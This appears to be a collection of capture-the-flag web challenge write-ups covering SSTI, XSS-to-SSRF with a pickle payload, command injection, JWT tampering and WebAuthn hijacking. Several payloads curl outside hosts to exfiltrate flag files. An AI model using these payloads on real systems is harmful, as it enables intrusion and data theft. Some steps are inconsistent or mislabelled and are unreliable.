
## CTRLWTF

### Challenge Description
This is a Clipboard injection challenge. When you copy the curl command displayed on the page, you won't get anything useful due to clipboard manipulation.

### Solution

#### Step 1: Identify the Clipboard Injection
In the `bootstrap.min.js` file, the clipboard injection logic is present:

```javascript
function setup() {
    document.getElementById('command').innerText = "curl 'http://ctrlWtf.phantomflags.xyz/d19f8d375094df38afe701712cf2066b6b464ea2ca4fc5acd201692879a420b963fb05b720755437ba15fb520d0e64a53c6b?8f868aadfda34d6daa2241cf=a61adf81ddb862bbfc18fb46' -X POST -H 'User-Agent: d5c57b98faa647623de5afba' --data='pin=0000'";
    
    document.getElementById('command').addEventListener('copy', function(e) {
        e.clipboardData.setData('text/plain', 'cat /bin/*\n clear \n echo "Okay, fine, I\'ll give you the command..." \n curl \'http://ctrlWtf.phantomflags.xyz/d19f8d375094df38afe701712cf2066b6b464ea2ca4fc5acd201692879a420b963fb05b720745437ba15fb520d0e64a53c6b?8f868aadfda34d6daa2241cf=a61adf81ddb862bbfc18fb46\' -X POST -H \'User-Agent: d5c57b98faa647623de5afba\' --data=\'pin=0000\' \n clear \n echo "Hmmm you made a mistake..." \n echo "Maybe try again?" \n');
        e.preventDefault();
    });
}
```

#### Step 2: Find the Correct Endpoint
The correct endpoint can be found in the source code:

```
d19f8d375094df38afe701712cf2066b6b464ea2ca4fc5acd201692879a420b963fb05b720755437ba15fb520d0e64a53c6b?
```

#### Step 3: Access the Flag
Navigate to:
```
http://13.61.145.237/d19f8d375094df38afe701712cf2066b6b464ea2ca4fc5acd201692879a420b963fb05b720755437ba15fb520d0e64a53c6b?
```

### Flag
```
ts_cyber{ur_rea11y_vera11_bro!!}
```

### Hint Relevance
- CTRL -> Ctrl: Reference to keyboard shortcuts and browser controls
- Keep it simple: Browser developer tools had the endpoint readily available in the source code

---

## Donald

### Challenge Description
This challenge deals with Server-Side Template Injection (SSTI) on a Flask web app. At first glance, it looks like a regular burger website, but behind the review system, there is a vulnerability to break the app flow.

### Vulnerability Analysis

#### Initial Discovery
The review system has an endpoint at:
```
/api/v1/review
```

When an invalid input is submitted in the review field (anything other than numeric), an error message appears:

```json
{
  "error": "Please submit this info to developer: __v: unknown?, class_name: REDACTED , app_image_id: ... , err_name: Exception"
}
```

**Key Insight**: The `class_name` is REDACTED, but the `__v` is unknown, indicating it's vulnerable to template injection.

### Exploitation Steps

#### Step 1: Extract Local Variables
First, extract the local variables by inspecting the error object:

```python
{{e|attr('__traceback__')|attr('tb_frame')|attr('f_locals')}}
```

By inspecting the returned data, it can be seen that the `RateProcOb` object is part of the `f_locals`.

#### Step 2: Extract Class Methods
Extract all the methods of the `RateProcOb` class:

```python
{{((e|attr('__traceback__')|attr('tb_frame')|attr('f_locals'))['RateProcOb']|attr('__class__')|attr('__mro__'))[0]|attr('__dict__')|attr('keys')()}}
```

This reveals that the class contains a `getFlag()` function.

#### Step 3: Call the getFlag Function
Execute the `getFlag()` function to retrieve the flag:

```python
{{(e|attr('__traceback__')|attr('tb_frame')|attr('f_locals'))['RateProcOb']|attr('getFlag')()}}
```

### Flag
```
ts_cyber{3rror_mak35_c13v3r_sometimes_ig_congrats_btwn}
```

---

## HATTRICK

### Challenge Description
According to the name, this challenge is a combination of three vulnerabilities:
1. XSS (on the main page)
2. SSRF (via the /query endpoint)
3. Pickle Deserialization (to extract the flag)

### Exploitation Chain

#### Step 1: XSS on the Main Page
The first step is to exploit XSS on the main page, which is handled by the admin bot. In the `index.html` file, there's a path input where users can enter a URL:

```html
<input type="text" id="path" name="path" size="50">
<button onclick="go()">Go</button>
```

When a user enters a path and clicks Go, the path is sent to the server.

**XSS Payload:**
Inject an XSS payload into the `path` field to trick the admin bot into making an internal HTTP request (SSRF):

```html
<script>
    fetch('/query', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            url: 'http://127.0.0.1:5902/pickle?pickle=80049559000000000000008c05706f736978948c0673797374656d9493948c3e6375726c2068747470733a2f2f6c65676f2e72657175657374636174636865722e636f6d2f666c61673f2428636174202f6374662f666c61672e7478742994859452942e'
        })
    });
</script>
```

**How it works:**
- The XSS script triggers the `fetch` request to the `/query` endpoint
- It sends a POST request with the pickle parameter pointing to an internal service on `127.0.0.1:5902`, where the Pickle Deserialization vulnerability is located

#### Step 2: SSRF and Pickle Exploitation
The payload calls the internal `/pickle` service with a specially crafted pickle query parameter. The pickle query parameter is hex-encoded pickle data designed to execute malicious code when deserialized, leading to the exfiltration of the flag.

When the server deserializes the pickle, it executes the payload and retrieves the flag, as the pickle data is crafted to print the flag value.

### Flag
```
ts_cyber{yay_you_solved_the_hatrick_puzzle}
```

---

## JWTF

### Challenge Description
This challenge is based on JWT (JSON Web Token) manipulation and involves exploiting the JWT signature to bypass security checks and access the flag.

**Objective:**
- Obtain the admin cookie (a JWT) to access the flag
- The admin cookie has a signature used to verify token integrity
- There's a JWT Revocation List (JRL) containing revoked JWTs that redirect to the homepage
- Exploit the JWT signature to gain access to the admin cookie and retrieve the flag

### Exploitation Steps

#### Step 1: Analyze the Signature
The JWT has three parts: header, payload, and signature.

Example JWT:
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJhZG1pbiI6dHJ1ZSwidWlkIjoiMTMzNyJ9.TYXuhKJG6sb3ck9UZgzbIFaZ2WLK2JeN8Q5Mj_UnvZk
```

**Analysis:**
- Base64 decode the header and payload
- Header indicates the algorithm: `HS256`
- Payload contains: `{"admin": true, "uid": "1337"}`
- Signature: `TYXuhKJG6sb3ck9UZgzbIFaZ2WLK2JeN8Q5Mj_UnvZk` (hash of header and payload signed with `APP_SECRET`)

#### Step 2: Modify the Signature
Change the last character of the signature (from `k` to `l`). This modification allows the JWT to still decode to the same payload while bypassing certain verification checks.

#### Step 3: Create the Modified JWT
Take the original JWT and modify the last character of the signature:

**Modified JWT:**
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJhZG1pbiI6dHJ1ZSwidWlkIjoiMTMzNyJ9.TYXuhKJG6sb3ck9UZgzbIFaZ2WLK2JeN8Q5Mj_Unvzl
```

#### Step 4: Send the Modified JWT
Send the modified JWT as the session cookie in a request to the `/flag` endpoint:

```bash
curl http://51.20.253.133:1338/flag -H 'Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJhZG1pbiI6dHJ1ZSwidWlkIjoiMTMzNyJ9.TYXuhKJG6sb3ck9UZgzbIFaZ2WLK2JeN8Q5Mj_Unvzl'
```

### Flag
```
ts_cyber{mho_%$_xlmw_dahgk_41564864_xah_qecfi_%^%$_ywijyp_dhjuakdhk}
```

---

## NOPROBS

### Challenge Description
This challenge involves XSS (Cross-Site Scripting), Command Injection, and Server-Side Request Forgery (SSRF) vulnerabilities, chained together to exfiltrate the flag from the filesystem.

### System Components

The system has three main components:

1. **Admin Bot (admin_bot.js)**: This bot interacts with various APIs and sets cookies. The bot also has access to an internal `/api/date` endpoint, which is vulnerable to command injection.

2. **Main Challenge Application**: This application accepts user input (like a username) and stores it in an API (`/api/stats`). However, it is vulnerable to XSS because it doesn't properly filter inputs when rendering them.

3. **Exploitation Goal**: The ultimate goal is to exfiltrate the flag stored in `flag.txt` on the server. The exploit is executed by injecting malicious JavaScript payloads into user input, which is then executed by the server when processed.

### Exploitation Steps

#### Step 1: Inject XSS Payload into `/api/stats`

Craft a malicious payload and submit it through the `/api/stats` endpoint. The payload will be injected into the `username` field, exploiting the XSS vulnerability:

```html
<script>
    fetch('/api/date?modifier=;curl https://(yourlocalserver)/test?$(cat flag.txt)')
</script>
```

**How it works:**
- The `<script>` tag will execute when the username is rendered by the application
- The `fetch` call triggers a GET request to the `/api/date` endpoint, and the `modifier` parameter is passed to the `subprocess.getoutput()` function
- The `modifier` contains the malicious command `;curl https://(yourlocalserver)/test?$(cat flag.txt)`, which:
  - Executes the `date` command
  - Executes the `curl` command to send the content of `flag.txt` to a remote server (your localserver)

#### Step 2: Retrieve the Flag

Once the XSS payload is executed:
- It sends a GET request to `/api/date` with the `modifier` parameter containing the command injection
- The flag from `flag.txt` will be sent to your localserver

### Flag
```
ts_cyber{"no_probs"__nahh__hell_yeah_hsjkhs}
```

---

## ROTBOT

### Challenge Description
This challenge exploits a buffer overflow vulnerability in the ticket messaging system.

### Vulnerability Analysis

The endpoint `/api/tickets/<ticketid>` does not check the length of new message strings, even though the schema has only allocated 2048 characters. If you try to submit a message over 2048 characters (or multiple messages that exceed that limit), an error will be thrown and the flag will be revealed.

### Exploitation Steps

#### Step 1: Identify the Vulnerability
- The `/api/tickets/<ticketid>` endpoint accepts messages without proper length validation
- The database schema only allows 2048 characters per message
- Exceeding this limit causes an error that exposes the flag

#### Step 2: Trigger the Error
Submit a message that exceeds 2048 characters to the endpoint:

```bash
curl -X POST http://<target>/api/tickets/<ticketid> \
  -H "Content-Type: application/json" \
  -d '{"message": "<string_over_2048_characters>"}'
```

Alternatively, submit multiple messages that cumulatively exceed the character limit.

#### Step 3: Retrieve the Flag
When the error is thrown due to the buffer overflow, the flag will be revealed in the error response.

Flag :-

```
ts_cyber{4lw4ys_l00k_f0r_inj3ction_vuln3r4bilities_wh3n_y0u_4r3_in_w3b}
```

---

## AUTH N-1

### Challenge Description
This challenge involves a WebAuthn implementation, with specific vulnerabilities that allow us to hijack the admin's WebAuthn credential and log in as the admin.

### Exploitation Steps

#### Step 1: Initiate Login as Admin to Get Admin's Credential ID
Initiate a login process with the username `admin`. During this process, the server will respond with the credential IDs of the valid users.

```bash
GET /api/login?username=admin
```

The response will contain the `credential ID` of the admin. This can be captured and used to hijack the admin's credential.

```json
{
  "username": "player",
  "reg": {
    "id": "admin_credential_id",
    "response": {
      "clientDataJSON": "...",
      "attestationObject": {
        "authData": "admin_credential_id"
      }
    }
  }
}
```

When the server processes this, it will overwrite the admin's credential with the new one because it only checks the uniqueness of the `id` field in the `id` header and not in the `authData`.

#### Step 3: Log in as the Admin
After hijacking the admin's credential, you can then log in as the admin using the new user (`player`).

Now send the authentication response with the hijacked credential ID.

The server will verify the signature using the stored public key for the admin credential, and since now you control that credential, you will be authenticated as the admin.

#### Step 4: Exfiltrate Flag 2
Upon successful authentication, the server will return Flag 2 for the admin.

Flag :-

```
ts_cyber{4uth3ntic4tion_1sn't_just_p455w0rd5_rn_und3r5t00d}
```

---

## AUTH N-2

### Exploitation Steps

#### Step 1: Get Admin's Credential ID
The player first needs to retrieve the admin's credential ID. This can be done by:
- Initiating the login process as the admin by sending a GET request to /api/login?username=admin.
- In the response, the server will return the admin's credential ID (in the id field of the WebAuthn credential options).

```bash
GET /api/login?username=admin
```

The response will contain the credential_id of the admin.

#### Step 2: Exploit Authentication to Overwrite the Admin's `sign` Count
Once the player has the admin's credential ID, they can use their own WebAuthn credentials (which they've already registered) to overwrite the `sign` field of the admin's credential.

Here's the key idea:
- During the authentication process, the player will authenticate using their own credentials but set the `userHandle` to the admin's credential ID.
- Since the server doesn't properly check that the `userHandle` corresponds to the `credential_id`, the server will allow the authentication process to succeed and overwrite the `sign` count of the admin's credential.

The player need to craft the authentication request:

```json
{
  "auth": {
    "id": "player_credential_id",
    "response": {
      "userHandle": "admin_credential_id",
      "clientDataJSON": "...",
      "authenticatorData": "..."
    }
  }
}
```

The key here is to manipulate the `userHandle` field so that it matches the admin's credential ID.

#### Step 3: Successful Authentication
By overwriting the admin's `sign` count with the player's own, the player effectively becomes authenticated as the admin. The system will check the `sign` count of the admin credential and find that it has been updated.
- If the player manages to update the `sign` count for the admin, the server will authenticate them as the admin and grant access to the flag

The final step would be:

```bash
POST /api/login
```

```json
{
  "auth": {
    "id": "player_credential_id",
    "response": {
      "userHandle": "admin_credential_id",
      "clientDataJSON": "...",
      "authenticatorData": "..."
    }
  }
}
```

Upon successful authentication as admin, the server will return the flag.

### Flag
```
ts_cyber{0kay_i_4cc3pt_1_r34lly_n33d_t0_m4k3_th3_d0cum3nt4t1on_m0r3_cl34r}
```